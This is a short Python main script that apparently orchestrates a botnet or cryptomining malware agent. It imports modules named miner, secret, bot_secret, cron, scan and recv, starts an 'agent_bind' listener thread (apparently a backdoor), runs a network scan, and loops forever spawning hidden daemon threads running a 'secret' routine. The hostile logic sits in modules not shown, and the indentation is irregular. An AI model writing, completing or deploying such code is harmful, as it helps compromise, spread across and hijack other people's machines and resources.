import  time , threading , random

from miner  import miner
from secret import secret
from cron import cron
from bot import bot_secret
from exec  import uname_n
from scan  import execute_scan

from recv import agent_bind

import os


def main() :
   

# machine_name = uname_n()


 agent_bin_func   = threading.Thread(target=agent_bind)
 agent_bin_func.start()


          
# execute_scan_func   = threading.Thread(target=execute_scan)
 #execute_scan_func.start()
 execute_scan()



 while True:
  
  

  secret_func  = threading.Thread(target=secret, daemon=True)
  secret_func.start()

 # cron_func = threading.Thread(target=cron , daemon=True)
#  cron_func.start()

  #get_range_func = threading.Thread(target=get_range , daemon=True)
  #get_range_func.start()


 
   

  n_sleep = random.randint(1, 10)   
  print('sleep for ' + str(n_sleep))
  time.sleep(n_sleep)

  
#sleep random  num






main()

 




